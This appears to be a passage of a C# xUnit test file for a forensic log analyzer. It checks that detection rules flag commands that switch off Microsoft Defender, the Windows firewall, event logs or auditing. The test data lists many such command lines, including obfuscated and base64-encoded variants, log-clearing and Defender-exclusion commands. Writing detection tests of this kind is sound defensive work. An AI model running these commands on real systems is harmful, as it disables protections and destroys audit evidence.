using System.Text;
using System.Text.RegularExpressions;
using LogAnalyzer.Core.Models;
using LogAnalyzer.Core.Services;
using LogAnalyzer.Dfir.Analysis;
using LogAnalyzer.Dfir.Detection;
using LogAnalyzer.Dfir.Model;
using LogAnalyzer.Testing;
using Xunit;

namespace LogAnalyzer.Dfir.Tests;

/// <summary>
/// One line for every way in which a command switches off a protection of the station, or only names it, asked of both judges: the session rules (<see cref="EventRules"/>) and the
/// investigation (<see cref="Correlation"/>). A command line is read from Security 4688 and from Sysmon 1, a script from PowerShell 4104. The commands are texts: nothing runs them.
/// In the texts „¦” is taken out (Microsoft Defender quarantined this assembly when it held such lines whole, see <see cref="Destructive"/>) and ‹…› is written as Base64 of UTF-16.
/// </summary>
public sealed class ProtectionCommandsTableTests
{
    private static readonly Dictionary<string, (string Rule, string Title)> Told = new()
    {
        ["SwitchOff"] = ("DEF-TAMPER", "Comandă de oprire a unei protecții Microsoft Defender"),
        ["ExclusionAdded"] = ("DEF-TAMPER", "Comandă de adăugare a unei excluderi în Microsoft Defender"),
        ["ServiceStopped"] = ("DEF-TAMPER", "Comandă de oprire sau dezactivare a unui serviciu Microsoft Defender"),
        ["FirewallOff"] = ("FIREWALL-OFF-COMMAND", "Comandă de oprire a paravanului de protecție Windows"),
        ["LogOff"] = ("LOG-OFF-COMMAND", "Comandă de oprire a unui jurnal de evenimente"),
        ["AuditOff"] = ("LOG-OFF-COMMAND", "Comandă de oprire a auditului Windows"),
        ["LogCleared"] = ("LOG-OFF-COMMAND", "Comandă de golire a unui jurnal de evenimente (necesită verificare)"),
    };

    private static string Text(string line) => Regex.Replace(line.Replace("¦", ""), "‹(.*?)›", m => Convert.ToBase64String(Encoding.Unicode.GetBytes(m.Groups[1].Value)), RegexOptions.Singleline);

    private static string Image(string line)
    {
        var first = line.StartsWith('"') ? line[1..line.IndexOf('"', 1)] : line.Split(' ')[0];
        var name = first[(first.LastIndexOf('\\') + 1)..].Replace("%comspec%", "cmd");
        return @"C:\Windows\System32\" + (name.EndsWith(".exe", StringComparison.OrdinalIgnoreCase) ? name : name + ".exe");
    }

    private static string Xml(params (string Name, string Value)[] fields) =>
        "<EventData>" + string.Concat(fields.Select(f => $"<Data Name='{f.Name}'>{System.Net.WebUtility.HtmlEncode(f.Value)}</Data>")) + "</EventData>";

    /// <summary>The same record for the session and for the investigation.</summary>
    private static (ParsedEvent Session, TimelineEvent Investigation) Record(int id, string provider, string channel, params (string Name, string Value)[] fields)
    {
        var at = new DateTime(2027, 1, 11, 9, 0, 0, DateTimeKind.Utc);
        return (new ParsedEvent { EventId = id, TimeCreated = at, ProviderName = provider, MachineName = "LAB-PC", Level = "Information", Message = "", XmlData = Xml(fields) },
            new TimelineEvent
            {
                Time = Timestamp.FromUtc(at, "", "t"), Source = "EventLog:" + channel, EventId = id.ToString(), EvidenceId = "E", Locator = "EventRecordID=1", Summary = "s", Host = "LAB-PC",
                Fields = fields.ToDictionary(f => f.Name, f => f.Value),
            });
    }

    private static IEnumerable<(string From, ParsedEvent Session, TimelineEvent Investigation)> Started(string line)
    {
        var (s, i) = Record(4688, "Microsoft-Windows-Security-Auditing", "Security", ("SubjectUserName", "ana"), ("NewProcessName", Image(line)), ("CommandLine", line));
        yield return ("4688", s, i);
        (s, i) = Record(1, "Microsoft-Windows-Sysmon", "Microsoft-Windows-Sysmon/Operational", ("Image", Image(line)), ("OriginalFileName", "-"), ("CommandLine", line), ("User", @"LAB\ana"));
        yield return ("Sysmon 1", s, i);
    }

    private static IEnumerable<(string From, ParsedEvent Session, TimelineEvent Investigation)> Logged(string script)
    {
        var (s, i) = Record(4104, "Microsoft-Windows-PowerShell", "Microsoft-Windows-PowerShell/Operational", ("MessageNumber", "1"), ("MessageTotal", "1"), ("ScriptBlockText", script), ("Path", ""));
        yield return ("4104", s, i);
    }

    private static List<string> Rules(TimelineEvent e) => Correlation.Run([e]).Select(f => f.RuleId).Where(r => Told.Values.Any(t => t.Rule == r)).ToList();

    private static List<string> Titles(ParsedEvent e) =>
        EventRules.Judge(e) is { } j ? Told.Values.Select(t => t.Title).Where(t => j.Title == t || j.Seen.Contains($"„{t}”")).ToList() : [];

    private static void Seen(string act, IEnumerable<(string From, ParsedEvent Session, TimelineEvent Investigation)> records)
    {
        foreach (var (from, session, investigation) in records)
        {
            Assert.Equal($"{from} {Told[act].Rule}", $"{from} {string.Join(' ', Rules(investigation))}");
            Assert.Equal($"{from} {Told[act].Title}", $"{from} {string.Join("; ", Titles(session))}");
        }
    }

    private static void NotSeen(IEnumerable<(string From, ParsedEvent Session, TimelineEvent Investigation)> records)
    {
        foreach (var (from, session, investigation) in records)
        {
            Assert.Equal($"{from} ", $"{from} {string.Join(' ', Rules(investigation))}");
            Assert.Equal($"{from} ", $"{from} {string.Join("; ", Titles(session))}");
        }
    }

    [Theory]
    // H1: „rem”, „::” and „@rem” begin a comment in cmd only; in PowerShell „#” and „<# #>”
    [InlineData("ServiceStopped", "cmd /c echo x & sc stop Win¦Defend")]
    [InlineData("ServiceStopped", "cmd /c echo # & sc stop Win¦Defend")]
    [InlineData("ServiceStopped", "cmd /c rem & sc stop Win¦Defend")]
    [InlineData("ServiceStopped", "cmd /c \"sc stop Win¦Defend & rem x\"")]
    [InlineData("ServiceStopped", "powershell -c \"rem ; Stop-Service Win¦Defend\"")]
    [InlineData("ServiceStopped", "powershell.exe -NoProfile rem; Stop-Service Win¦Defend")]
    // H2: the text of an encoded command
    [InlineData("FirewallOff", "powershell.exe -NoP -W Hidden -enc ‹Set-NetFire¦wallProfile -All -Enabled False›")]
    [InlineData("FirewallOff", "powershell.exe -NoP -W Hidden -e ‹Set-NetFire¦wallProfile -All -Enabled False›")]
    [InlineData("FirewallOff", "powershell.exe -NoP -W Hidden -ec ‹Set-NetFire¦wallProfile -All -Enabled False›")]
    [InlineData("FirewallOff", "powershell.exe -NoP -W Hidden -en ‹Set-NetFire¦wallProfile -All -Enabled False›")]
    [InlineData("FirewallOff", "powershell.exe -NoP -W Hidden -encod ‹Set-NetFire¦wallProfile -All -Enabled False›")]
    [InlineData("FirewallOff", "powershell.exe -NoP -W Hidden -EncodedCommand ‹Set-NetFire¦wallProfile -All -Enabled False›")]
    [InlineData("FirewallOff", "powershell.exe -NoP -W Hidden /enc ‹Set-NetFire¦wallProfile -All -Enabled False›")]
    [InlineData("FirewallOff", "powershell.exe -NoP -W Hidden –EncodedCommand ‹Set-NetFire¦wallProfile -All -Enabled False›")]
    [InlineData("FirewallOff", "powershell.exe -NoP -W Hidden --enc ‹Set-NetFire¦wallProfile -All -Enabled False›")]
    [InlineData("ServiceStopped", "pwsh -enc ‹Stop-Service Win¦Defend›")]
    [InlineData("ServiceStopped", "cmd /c powershell -enc ‹Stop-Service Win¦Defend›")]
    [InlineData("ServiceStopped", "powershell -ExecutionPolicy Bypass -enc \"‹Stop-Service Win¦Defend›\"")]
    // M1: a text that is shown and handed to a shell, or written to a script that is then run
    [InlineData("SwitchOff", "cmd /c echo Set-Mp¦Preference -Disable¦RealtimeMonitoring $true | powershell -")]
    [InlineData("SwitchOff", "cmd /c echo Set-Mp¦Preference -Disable¦RealtimeMonitoring $true > x.ps1 & powershell -f x.ps1")]
    [InlineData("SwitchOff", "cmd /c \"echo Set-Mp¦Preference -Disable¦RealtimeMonitoring $true > x.ps1 & powershell -File x.ps1\"")]
    [InlineData("SwitchOff", "cmd /c echo Set-Mp¦Preference -Disable¦RealtimeMonitoring $true | powershell -NoProfile -Command -")]
    [InlineData("SwitchOff", "powershell -c \"echo 'Set-Mp¦Preference -Disable¦RealtimeMonitoring $true' | iex\"")]
    [InlineData("SwitchOff", "cmd /c echo Set-Mp¦Preference -Disable¦RealtimeMonitoring $true|powershell")]
    [InlineData("SwitchOff", "cmd /c (echo Set-Mp¦Preference -Disable¦RealtimeMonitoring $true) | powershell -")]
    [InlineData("ServiceStopped", "cmd /c echo net stop Win¦Defend | cmd")]
    [InlineData("ServiceStopped", "cmd /c echo sc stop Win¦Defend > %temp%\\a.bat & %temp%\\a.bat")]
    [InlineData("ServiceStopped", "cmd /c echo.net stop Win¦Defend|cmd")]
    [InlineData("ServiceStopped", "cmd /c (echo @echo off& echo net stop Win¦Defend)>a.cmd & call a.cmd")]
    // M2: the other ways, services, registry, netsh, logs, audit
    [InlineData("ServiceStopped", "sc stop Win¦Defend")]
    [InlineData("ServiceStopped", "sc.exe \\\\PC1 stop Win¦Defend")]
    [InlineData("ServiceStopped", "sc config Win¦Defend start= disabled")]
    [InlineData("ServiceStopped", "sc config Win¦Defend start=disabled")]
    [InlineData("ServiceStopped", "sc delete Win¦Defend")]
    [InlineData("ServiceStopped", "net stop Win¦Defend /y")]
    [InlineData("ServiceStopped", "net1 stop Win¦Defend")]
    [InlineData("ServiceStopped", "net stop \"Windows Defender Antivirus Service\"")]
    [InlineData("ServiceStopped", "wmic service where \"name='Win¦Defend'\" call stopservice")]
    [InlineData("ServiceStopped", "wmic service where name='Win¦Defend' call changestartmode disabled")]
    [InlineData("ServiceStopped", "wmic service Win¦Defend call stopservice")]
    [InlineData("ServiceStopped", "wmic /node:PC1 service where (name=\"Win¦Defend\") call changestartmode \"Disabled\"")]
    [InlineData("ServiceStopped", "cmd /c s^c stop Win^Defend")]
    [InlineData("ServiceStopped", "cmd /csc stop Win¦Defend")]
    [InlineData("ServiceStopped", "cmd.exe /d /s /c \"sc stop Win¦Defend\"")]
    [InlineData("ServiceStopped", "\"C:\\Windows\\System32\\cmd.exe\" /c net stop Win¦Defend")]
    [InlineData("ServiceStopped", "%comspec% /c sc stop Win¦Defend")]
    [InlineData("ServiceStopped", "reg add HKLM\\SYSTEM\\CurrentControlSet\\Services\\Win¦Defend /v Start /t REG_DWORD /d 4 /f")]
    [InlineData("ServiceStopped", "psexec -s sc stop Win¦Defend")]
    [InlineData("ServiceStopped", "schtasks /create /tn x /tr \"sc stop Win¦Defend\" /sc once")]
    [InlineData("ServiceStopped", "sc create x binPath= \"cmd /c net stop Win¦Defend\"")]
    [InlineData("ServiceStopped", "forfiles /p c:\\ /c \"cmd /c sc stop Win¦Defend\"")]
    [InlineData("ServiceStopped", "cmd /c if exist c:\\x (sc stop Win¦Defend) else (echo no)")]
    [InlineData("ServiceStopped", "cmd /c for %i in (1) do sc stop Win¦Defend")]
    [InlineData("ServiceStopped", "cmd /c start \"\" /b sc stop Win¦Defend")]
    [InlineData("ServiceStopped", "runas /user:adm \"sc stop Win¦Defend\"")]
    [InlineData("ServiceStopped", "cmd /c \"\"C:\\Windows\\System32\\sc.exe\" stop Win¦Defend\"")]
    [InlineData("FirewallOff", "netsh advf¦irewall set allprofiles state off")]
    [InlineData("FirewallOff", "netsh advf set allp state off")]
    [InlineData("FirewallOff", "netsh adv se a st of")]
    [InlineData("FirewallOff", "netsh firewall set opmode disable")]
    [InlineData("FirewallOff", "netsh firewall set opmode mode=disable")]
    [InlineData("FirewallOff", "netsh advf¦irewall set currentprofile state off")]
    [InlineData("FirewallOff", "sc stop mpssvc")]
    [InlineData("FirewallOff", "sc config mpssvc start= disabled")]
    [InlineData("FirewallOff", "net stop MpsSvc")]
    [InlineData("FirewallOff", "reg add HKLM\\SYSTEM\\CurrentControlSet\\Services\\SharedAccess\\Parameters\\FirewallPolicy\\StandardProfile /v Enable¦Firewall /t REG_DWORD /d 0 /f")]
    [InlineData("SwitchOff", "reg add \"HKLM\\SOFTWARE\\Policies\\Microsoft\\Windows Defender\" /v Disable¦AntiSpyware /t REG_DWORD /d 1 /f")]
    [InlineData("SwitchOff", "reg.exe ADD \"HKLM\\SOFTWARE\\Policies\\Microsoft\\Windows Defender\" /f /v Disable¦AntiSpyware /d 0x1")]
    [InlineData("SwitchOff", "reg add \"HKLM\\SOFTWARE\\Policies\\Microsoft\\Windows Defender\\Real-Time Protection\" /v Disable¦RealtimeMonitoring /t REG_DWORD /d 1 /f")]
    [InlineData("LogOff", "sc config EventLog start= disabled")]
    [InlineData("LogOff", "sc stop eventlog")]
    [InlineData("LogOff", "net stop \"Windows Event Log\"")]
    [InlineData("LogOff", "net stop eventlog")]
    [InlineData("LogOff", "wevt¦util sl Security /e:false")]
    [InlineData("LogOff", "wevt¦util.exe set-log Security /enabled:false")]
    [InlineData("LogCleared", "wevt¦util cl Security")]
    [InlineData("LogCleared", "cmd /c wevt¦util cl Security")]
    [InlineData("LogCleared", "wevt¦util clear-log Security /bu:x.evtx")]
    [InlineData("LogCleared", "wevt¦util /q:true cl System")]
    [InlineData("AuditOff", "audit¦pol /clear /y")]
    [InlineData("AuditOff", "audit¦pol.exe /clear")]
    [InlineData("AuditOff", "audit¦pol /set /subcategory:\"Logon\" /success:disable /failure:disable")]
    [InlineData("AuditOff", "audit¦pol /set /subcategory:\"Logon\" /success:disable")]
    [InlineData("AuditOff", "audit¦pol /set /category:* /success:disable /failure:disable")]
    // L2: read, looked for, explained, or switched on
    [InlineData("ExclusionAdded", "powershell Add-Mp¦Preference -ExclusionPath C:\\Temp")]
    [InlineData("ExclusionAdded", "powershell -c \"Add-Mp¦Preference -ExclusionPath 'C:\\Temp'\"")]
    // the same acts, written in other ways
    [InlineData("ServiceStopped", "powershell Stop-Service Win¦Defend")]
    [InlineData("ServiceStopped", "powershell \"Stop-Service Win¦Defend\"")]
    [InlineData("ServiceStopped", "powershell -nop -c \"& {Stop-Service Win¦Defend}\"")]
    [InlineData("ServiceStopped", "cmd.exe /c \"sc stop Win¦Defend && sc config Win¦Defend start= disabled\"")]
    [InlineData("ServiceStopped", "sc stop \"Win¦Defend\"")]
    [InlineData("ServiceStopped", "sc.exe  stop   Win¦Defend")]
    [InlineData("ServiceStopped", "cmd /V:ON /C sc stop Win¦Defend")]
    [InlineData("ServiceStopped", "C:\\Windows\\System32\\net.exe stop Win¦Defend")]
    [InlineData("ServiceStopped", "cmd /c (sc stop Win¦Defend)")]
    [InlineData("ServiceStopped", "cmd /c @sc stop Win¦Defend")]
    [InlineData("ServiceStopped", "cmd /c @echo off & sc stop Win¦Defend")]
    [InlineData("ServiceStopped", "cmd /c @echo off && sc stop Win¦Defend")]
    [InlineData("ServiceStopped", "cmd /c echo a > nul & sc stop Win¦Defend")]
    [InlineData("ServiceStopped", "cmd /c echo \"a\" & sc stop Win¦Defend")]
    [InlineData("ServiceStopped", "cmd /c sc stop Win¦Defend ^& echo x")]
    [InlineData("ServiceStopped", "powershell -c \"iex 'Stop-Service Win¦Defend'\"")]
    [InlineData("ServiceStopped", "cmd /c echo a|sc stop Win¦Defend")]
    [InlineData("ServiceStopped", "cmd /c ver||sc stop Win¦Defend")]
    [InlineData("ServiceStopped", "cmd /c if 1==1 sc stop Win¦Defend")]
    [InlineData("ServiceStopped", "cmd /c call sc stop Win¦Defend")]
    [InlineData("ServiceStopped", "powershell -w hidden -ep bypass -c Stop-Service Win¦Defend")]
    [InlineData("ServiceStopped", "powershell -Command \"Get-Service Win¦Defend | Stop-Service -Force\"")]
    [InlineData("ServiceStopped", "powershell.exe -NoLogo -Command Stop-Service -Name Win¦Defend -Force -ErrorAction SilentlyContinue")]
    [InlineData("ServiceStopped", "sc.exe stop win¦defend 4:5:3 \"test\"")]
    [InlineData("ServiceStopped", "net  stop  \"Win¦Defend\"")]
    [InlineData("ServiceStopped", "cmd /c net stop Win¦Defend 2>nul")]
    [InlineData("ServiceStopped", "cmd /c net stop Win¦Defend>nul 2>&1")]
    [InlineData("ServiceStopped", "cmd /c>nul sc stop Win¦Defend")]
    [InlineData("ServiceStopped", "cmd /q /c \"net stop Win¦Defend\"")]
    [InlineData("SwitchOff", "cmd /c echo Y | reg add \"HKLM\\SOFTWARE\\Policies\\Microsoft\\Windows Defender\" /v Disable¦AntiSpyware /t REG_DWORD /d 1")]
    [InlineData("LogOff", "wevt¦util.exe sl \"Microsoft-Windows-PowerShell/Operational\" /e:false")]
    [InlineData("LogOff", "wevt¦util sl Microsoft-Windows-PowerShell/Operational /e:FALSE")]
    [InlineData("AuditOff", "audit¦pol /set /category:\"Logon/Logoff\" /success:disable /failure:enable")]
    [InlineData("FirewallOff", "netsh -r PC1 advf¦irewall set all state off")]
    [InlineData("FirewallOff", "cmd /c netsh advf¦irewall set allprofiles state off")]
    [InlineData("FirewallOff", "cmd /c \"netsh advf¦irewall set allprofiles state off & echo gata\"")]
    [InlineData("FirewallOff", "netsh advf¦irewall set privateprofile state off")]
    [InlineData("FirewallOff", "netsh.exe firewall set opmode mode = disable")]
    public void A_command_line_that_asks_for_it_is_told(string act, string line) => Seen(act, Started(Text(line)));

    [Theory]
    // H1: „rem”, „::” and „@rem” begin a comment in cmd only; in PowerShell „#” and „<# #>”
    [InlineData("FirewallOff", "rem ; Set-NetFire¦wallProfile -All -Enabled False")]
    [InlineData("FirewallOff", "@rem ; Set-NetFire¦wallProfile -All -Enabled False")]
    [InlineData("FirewallOff", ":: ; Set-NetFire¦wallProfile -All -Enabled False")]
    [InlineData("FirewallOff", "rem x & Set-NetFire¦wallProfile -All -Enabled False")]
    [InlineData("ServiceStopped", "rem ; Stop-Service Win¦Defend")]
    [InlineData("ServiceStopped", ":: ; Stop-Service Win¦Defend")]
    [InlineData("ServiceStopped", "# x\nStop-Service Win¦Defend")]
    [InlineData("ServiceStopped", "<# a #> Stop-Service Win¦Defend")]
    [InlineData("ServiceStopped", "<# never closed\nStop-Service Win¦Defend")]
    [InlineData("ServiceStopped", "rem x\nnet stop Win¦Defend")]
    [InlineData("ServiceStopped", "Stop-Service<##>Win¦Defend")]
    [InlineData("SwitchOff", ":: ; Set-Mp¦Preference -Disable¦RealtimeMonitoring $true")]
    // H2: the text of an encoded command
    [InlineData("ServiceStopped", "powershell -enc ‹Stop-Service Win¦Defend›")]
    [InlineData("ServiceStopped", "Start-Process powershell -ArgumentList \"-enc ‹Stop-Service Win¦Defend›\"")]
    [InlineData("ServiceStopped", "$b=\"‹Stop-Service Win¦Defend›\"; powershell -enc $b")]
    // H2: a command glued to { ( = ; | &
    [InlineData("FirewallOff", "try{Set-NetFire¦wallProfile -All -Enabled False}catch{}")]
    [InlineData("FirewallOff", "$p=Set-NetFire¦wallProfile -All -Enabled False")]
    [InlineData("FirewallOff", "$p = Set-NetFire¦wallProfile -All -Enabled False")]
    [InlineData("FirewallOff", "x;Set-NetFire¦wallProfile -All -Enabled False")]
    [InlineData("FirewallOff", "if($a){}Set-NetFire¦wallProfile -All -Enabled False")]
    [InlineData("FirewallOff", "$x=(Set-NetFire¦wallProfile -All -Enabled:$false)")]
    [InlineData("ServiceStopped", "if($true){Stop-Service Win¦Defend}")]
    [InlineData("ServiceStopped", "a|&{Stop-Service Win¦Defend}")]
    [InlineData("ServiceStopped", "&Stop-Service Win¦Defend")]
    [InlineData("ServiceStopped", "&{Stop-Service Win¦Defend}")]
    [InlineData("ServiceStopped", "(Stop-Service Win¦Defend)")]
    [InlineData("ServiceStopped", "$(Stop-Service Win¦Defend)")]
    [InlineData("ServiceStopped", "\"$(Stop-Service Win¦Defend)\"")]
    [InlineData("ServiceStopped", "@(Stop-Service Win¦Defend)")]
    [InlineData("ServiceStopped", ".{Stop-Service Win¦Defend}")]
    [InlineData("ServiceStopped", "& 'Stop-Service' Win¦Defend")]
    [InlineData("ServiceStopped", ". Stop-Service Win¦Defend")]
    [InlineData("ServiceStopped", "[void](Stop-Service Win¦Defend)")]
    [InlineData("ServiceStopped", "Invoke-Command -ComputerName PC1 -ScriptBlock {Stop-Service Win¦Defend}")]
    [InlineData("ServiceStopped", "function a{Stop-Service Win¦Defend};a")]
    [InlineData("ServiceStopped", "Stop-Service(Get-Service Win¦Defend)")]
    [InlineData("ServiceStopped", "if ($x) { a } Stop-Service Win¦Defend")]
    [InlineData("ServiceStopped", "Write-Host (Stop-Service Win¦Defend)")]
    [InlineData("ServiceStopped", "foreach($i in 1..2){Stop-Service Win¦Defend}")]
    // H2: a quotation mark escaped or doubled does not swallow the rest
    [InlineData("FirewallOff", "Write-Host it`'s; Set-NetFire¦wallProfile -All -Enabled False")]
    [InlineData("FirewallOff", "Write-Host 'it''s'; Set-NetFire¦wallProfile -All -Enabled False")]
    [InlineData("FirewallOff", "Write-Host \"a`\"b\"; Set-NetFire¦wallProfile -All -Enabled False")]
    [InlineData("FirewallOff", "Write-Host \"a\"\"b\"; Set-NetFire¦wallProfile -All -Enabled False")]
    [InlineData("FirewallOff", "Write-Host it's; Set-NetFire¦wallProfile -All -Enabled False")]
    [InlineData("ServiceStopped", "S`top-Ser`vice Win`Defend")]
    [InlineData("ServiceStopped", "Stop-Service `\n -Name Win¦Defend")]
    [InlineData("ServiceStopped", "Stop-Service -Name Win¦Defend,\n Spooler")]
    // M1: a text that is shown and handed to a shell, or written to a script that is then run
    [InlineData("SwitchOff", "echo 'Set-Mp¦Preference -Disable¦RealtimeMonitoring $true' | iex")]
    [InlineData("SwitchOff", "Write-Output 'Set-Mp¦Preference -Disable¦RealtimeMonitoring $true' | Invoke-Expression")]
    [InlineData("SwitchOff", "'Set-Mp¦Preference -Disable¦RealtimeMonitoring $true' | iex")]
    [InlineData("SwitchOff", "'Set-Mp¦Preference -Disable¦RealtimeMonitoring $true' | % { iex $_ }")]
    [InlineData("SwitchOff", "'Set-Mp¦Preference -Disable¦RealtimeMonitoring $true' | powershell -")]
    [InlineData("SwitchOff", "'Set-Mp¦Preference -Disable¦RealtimeMonitoring $true' | powershell -NoProfile -Command -")]
    [InlineData("SwitchOff", "iex 'Set-Mp¦Preference -Disable¦RealtimeMonitoring $true'")]
    [InlineData("SwitchOff", "$c='Set-Mp¦Preference -Disable¦RealtimeMonitoring $true'; iex $c")]
    [InlineData("SwitchOff", "$c=\"Set-Mp¦Preference -Disable¦RealtimeMonitoring `$true\"; iex \"$c\"")]
    [InlineData("SwitchOff", "iex ('Set-MpP'+'reference -Disable¦RealtimeMonitoring $true')")]
    [InlineData("SwitchOff", "'Set-Mp¦Preference -Disable¦RealtimeMonitoring $true' | Out-File x.ps1; .\\x.ps1")]
    [InlineData("SwitchOff", "Set-Content x.ps1 'Set-Mp¦Preference -Disable¦RealtimeMonitoring $true'; powershell -f x.ps1")]
    [InlineData("SwitchOff", "'Set-Mp¦Preference -Disable¦RealtimeMonitoring $true' > $env:TEMP\\x.ps1; & $env:TEMP\\x.ps1")]
    [InlineData("SwitchOff", "function r($t){iex $t}; r 'Set-Mp¦Preference -Disable¦RealtimeMonitoring $true'")]
    [InlineData("SwitchOff", "[scriptblock]::Create('Set-Mp¦Preference -Disable¦RealtimeMonitoring $true').Invoke()")]
    [InlineData("SwitchOff", "$ExecutionContext.InvokeCommand.InvokeScript('Set-Mp¦Preference -Disable¦RealtimeMonitoring $true')")]
    [InlineData("SwitchOff", "iex (@'\nSet-Mp¦Preference -Disable¦RealtimeMonitoring $true\n'@)")]
    [InlineData("SwitchOff", "cmd /c echo Set-Mp¦Preference -Disable¦RealtimeMonitoring $true | powershell -")]
    [InlineData("SwitchOff", "'Set-Mp¦Preference -Disable¦RealtimeMonitoring $true' | Set-Content a.ps1; iex (gc a.ps1 -raw)")]
    [InlineData("SwitchOff", "foreach($c in 'Set-Mp¦Preference -Disable¦RealtimeMonitoring $true','x'){iex $c}")]
    // M2: the other ways, services, registry, netsh, logs, audit
    [InlineData("ServiceStopped", "Get-Service Win¦Defend | Stop-Service -Force")]
    [InlineData("ServiceStopped", "spsv Win¦Defend")]
    [InlineData("ServiceStopped", "(Get-Service Win¦Defend).Stop()")]
    [InlineData("ServiceStopped", "$s=Get-Service Win¦Defend; $s.Stop()")]
    [InlineData("ServiceStopped", "Get-Service Win¦Defend | % { $_.Stop() }")]
    [InlineData("ServiceStopped", "'Win¦Defend' | Stop-Service")]
    [InlineData("ServiceStopped", "Get-Service | ? { $_.Name -eq 'Win¦Defend' } | Stop-Service")]
    [InlineData("ServiceStopped", "'Win¦Defend','Sense' | ForEach-Object { Stop-Service -Name $_ -Force }")]
    [InlineData("ServiceStopped", "$n='Win¦Defend'; Stop-Service $n")]
    [InlineData("ServiceStopped", "foreach($s in 'Win¦Defend','Sense'){ Stop-Service $s }")]
    [InlineData("ServiceStopped", "(gwmi Win32_Service -Filter \"Name='Win¦Defend'\").StopService()")]
    [InlineData("ServiceStopped", "(Get-WmiObject Win32_Service | ? {$_.Name -eq 'Win¦Defend'}).ChangeStartMode('Disabled')")]
    [InlineData("ServiceStopped", "Get-CimInstance Win32_Service -Filter \"Name='Win¦Defend'\" | Invoke-CimMethod -MethodName StopService")]
    [InlineData("ServiceStopped", "Set-Service Win¦Defend -StartupType Disabled")]
    [InlineData("ServiceStopped", "Set-Service -Name Win¦Defend -Status Stopped")]
    [InlineData("ServiceStopped", "Get-Service Win¦Defend | Set-Service -StartupType Disabled")]
    [InlineData("ServiceStopped", "sc.exe config Win¦Defend start= disabled")]
    [InlineData("ServiceStopped", "sc.exe config Sense start= disabled")]
    [InlineData("ServiceStopped", "sc.exe config WdNisSvc start=disabled")]
    [InlineData("ServiceStopped", "sc.exe stop Win¦Defend")]
    [InlineData("ServiceStopped", "Stop-Service WinDef*")]
    [InlineData("ServiceStopped", "Stop-Service -DisplayName 'Microsoft Defender Antivirus Service'")]
    [InlineData("ServiceStopped", "Start-Process sc.exe -ArgumentList 'stop','Win¦Defend' -Verb RunAs")]
    [InlineData("ServiceStopped", "Start-Process -FilePath sc.exe -ArgumentList 'stop Win¦Defend'")]
    [InlineData("ServiceStopped", "saps cmd '/c sc stop Win¦Defend'")]
    [InlineData("ServiceStopped", "Set-ItemProperty -Path HKLM:\\SYSTEM\\CurrentControlSet\\Services\\Win¦Defend -Name Start -Value 4")]
    [InlineData("ServiceStopped", "wmic service where \"name='Win¦Defend'\" call stopservice")]
    [InlineData("FirewallOff", "Set-ItemProperty -Path 'HKLM:\\x' -Name Enable¦Firewall -Value 0")]
    [InlineData("FirewallOff", "New-ItemProperty -Path HKLM:\\x -Name Enable¦Firewall -PropertyType DWord -Value 0 -Force")]
    [InlineData("FirewallOff", "Get-NetFire¦wallProfile | Set-NetFire¦wallProfile -Enabled False")]
    [InlineData("FirewallOff", "Stop-Service mpssvc")]
    [InlineData("FirewallOff", "Set-NetFire¦wallProfile -Profile Domain,Public,Private -Enabled False")]
    [InlineData("FirewallOff", "Set-NetFire¦wallProfile -Enabled ([Microsoft.PowerShell.Cmdletization.GeneratedTypes.NetSecurity.GpoBoolean]::False)")]
    [InlineData("SwitchOff", "New-ItemProperty -Path 'HKLM:\\SOFTWARE\\Policies\\Microsoft\\Windows Defender' -Name Disable¦AntiSpyware -Value 1 -PropertyType DWORD -Force")]
    [InlineData("SwitchOff", "Set-ItemProperty 'HKLM:\\SOFTWARE\\Policies\\Microsoft\\Windows Defender' Disable¦AntiSpyware 1")]
    [InlineData("SwitchOff", "sp -Path HKLM:\\x -Name Disable¦AntiSpyware -Value 1")]
    [InlineData("SwitchOff", "[Microsoft.Win32.Registry]::SetValue('HKEY_LOCAL_MACHINE\\SOFTWARE\\Policies\\Microsoft\\Windows Defender','Disable¦AntiSpyware',1)")]
    [InlineData("SwitchOff", "Set-ItemProperty -Path HKLM:\\x -Name Disable¦RealtimeMonitoring -Value 1 -Type DWord")]
    [InlineData("SwitchOff", "$p=@{Disable¦RealtimeMonitoring=$true}; Set-Mp¦Preference @p")]
    [InlineData("SwitchOff", "$t=$true; Set-Mp¦Preference -Disable¦RealtimeMonitoring $t")]
    [InlineData("LogCleared", "wevt¦util cl Security")]
    [InlineData("LogCleared", "Clear¦-EventLog -LogName Security")]
    [InlineData("LogCleared", "Clear¦-EventLog Security")]
    [InlineData("AuditOff", "audit¦pol /set /subcategory:\"Logon\" /success:disable /failure:disable")]
    // L2: read, looked for, explained, or switched on
    [InlineData("ExclusionAdded", "Add-Mp¦Preference -ExclusionPath @('C:\\a','C:\\b c')")]
    [InlineData("ExclusionAdded", "Add-Mp¦Preference -ExclusionPath @('C:\\a', 'C:\\b c')")]
    [InlineData("ExclusionAdded", "$p='C:\\Temp'; Add-Mp¦Preference -ExclusionPath $p")]
    [InlineData("ExclusionAdded", "Add-Mp¦Preference -ExclusionPath C:\\Temp")]
    [InlineData("ExclusionAdded", "Add-Mp¦Preference -ExclusionPath \"C:\\Temp\"")]
    [InlineData("ExclusionAdded", "Add-Mp¦Preference -ExclusionPath 'C:\\Temp','D:\\'")]
    // the same acts, written in other ways
    [InlineData("ServiceStopped", "Stop-Service -Name:Win¦Defend")]
    [InlineData("ServiceStopped", "Stop-Service -InputObject (Get-Service Win¦Defend)")]
    [InlineData("ServiceStopped", "\"Win¦Defend\" | % { sc.exe stop $_ }")]
    [InlineData("ServiceStopped", "Microsoft.PowerShell.Management\\Stop-Service Win¦Defend")]
    [InlineData("ServiceStopped", "Invoke-Expression -Command 'Stop-Service Win¦Defend'")]
    [InlineData("ServiceStopped", "'Stop-Service Win¦Defend' | Out-String | iex")]
    [InlineData("ServiceStopped", "& ([scriptblock]::Create('Stop-Service Win¦Defend'))")]
    [InlineData("ServiceStopped", "Start-Job { Stop-Service Win¦Defend }")]
    [InlineData("ServiceStopped", "Stop-Service Win¦Defend -Force -ErrorAction SilentlyContinue; Get-Date")]
    [InlineData("ServiceStopped", "Stop-Service -Force Win¦Defend")]
    [InlineData("ServiceStopped", "if (Test-Path x) { Stop-Service Win¦Defend } else { 1 }")]
    [InlineData("ServiceStopped", "switch ($a) { 1 { Stop-Service Win¦Defend } }")]
    [InlineData("ServiceStopped", "$sb = { Stop-Service Win¦Defend }; & $sb")]
    [InlineData("ServiceStopped", "while($true){Stop-Service Win¦Defend;sleep 1}")]
    [InlineData("ServiceStopped", "cmd /c \"net stop Win¦Defend\"")]
    [InlineData("ServiceStopped", "cmd.exe /c net stop Win¦Defend")]
